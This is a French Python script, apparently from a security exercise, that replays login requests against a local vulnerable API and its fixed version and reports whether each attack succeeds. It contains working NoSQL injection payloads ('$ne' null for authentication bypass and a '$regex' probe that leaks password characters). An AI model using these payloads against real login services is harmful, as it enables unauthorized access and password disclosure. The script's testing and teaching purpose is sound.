"""Rejoue les requêtes de l'exercice contre une API de connexion.

Usage :
  python attaque.py                          # API vulnérable (http://127.0.0.1:5001)
  python attaque.py http://127.0.0.1:5002    # API corrigée

Code de sortie : 0 si aucune attaque n'a réussi, 1 sinon.
"""
import sys

# (numéro, description, corps JSON, rôle) ; rôle : "normal" ou "attaque"
SCENARIOS = [
    ("0", "Connexion légitime", {"login": "admin", "mot_de_passe": "Admin#Queen2026"}, "normal"),
    ("1", "Mauvais mot de passe", {"login": "admin", "mot_de_passe": "faux"}, "normal"),
    ("2", "Contournement : mot_de_passe = {\"$ne\": null}",
     {"login": "admin", "mot_de_passe": {"$ne": None}}, "attaque"),
    ("3", "Sans compte : login et mot_de_passe = {\"$ne\": null}",
     {"login": {"$ne": None}, "mot_de_passe": {"$ne": None}}, "attaque"),
    ("4", "Fuite d'information : mot_de_passe = {\"$regex\": \"^A\"}",
     {"login": "admin", "mot_de_passe": {"$regex": "^A"}}, "attaque"),
]


def lancer(post):
    """`post(chemin, corps)` doit renvoyer (code_http, corps_json). Renvoie la liste des résultats."""
    resultats = []
    for numero, description, corps, role in SCENARIOS:
        code, reponse = post("/login", corps)
        if role == "attaque":
            verdict = "ATTAQUE RÉUSSIE" if code == 200 else "bloquée"
        else:
            verdict = "conforme" if code == (200 if numero == "0" else 401) else "ANOMALIE"
        resultats.append({"numero": numero, "description": description, "code": code,
                          "reponse": reponse, "verdict": verdict, "role": role})
    return resultats


def afficher(resultats):
    print(f"{'#':<2} {'Scénario':<62} {'HTTP':<5} Verdict")
    print("-" * 92)
    for r in resultats:
        print(f"{r['numero']:<2} {r['description']:<62} {r['code']:<5} {r['verdict']}")
        if r["code"] == 200:
            print(f"   -> connecté en tant que {r['reponse'].get('login')} ({r['reponse'].get('role')})")


def reussies(resultats):
    return [r for r in resultats if r["role"] == "attaque" and r["code"] == 200]


def main():
    import requests

    base = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:5001"

    def post(chemin, corps):
        r = requests.post(base + chemin, json=corps, timeout=5)
        try:
            return r.status_code, r.json()
        except ValueError:
            return r.status_code, {}

    print(f"Cible : {base}\n")
    resultats = lancer(post)
    afficher(resultats)
    n = len(reussies(resultats))
    print(f"\n{n} attaque(s) réussie(s) sur {sum(1 for r in resultats if r['role'] == 'attaque')}.")
    sys.exit(1 if n else 0)


if __name__ == "__main__":
    main()
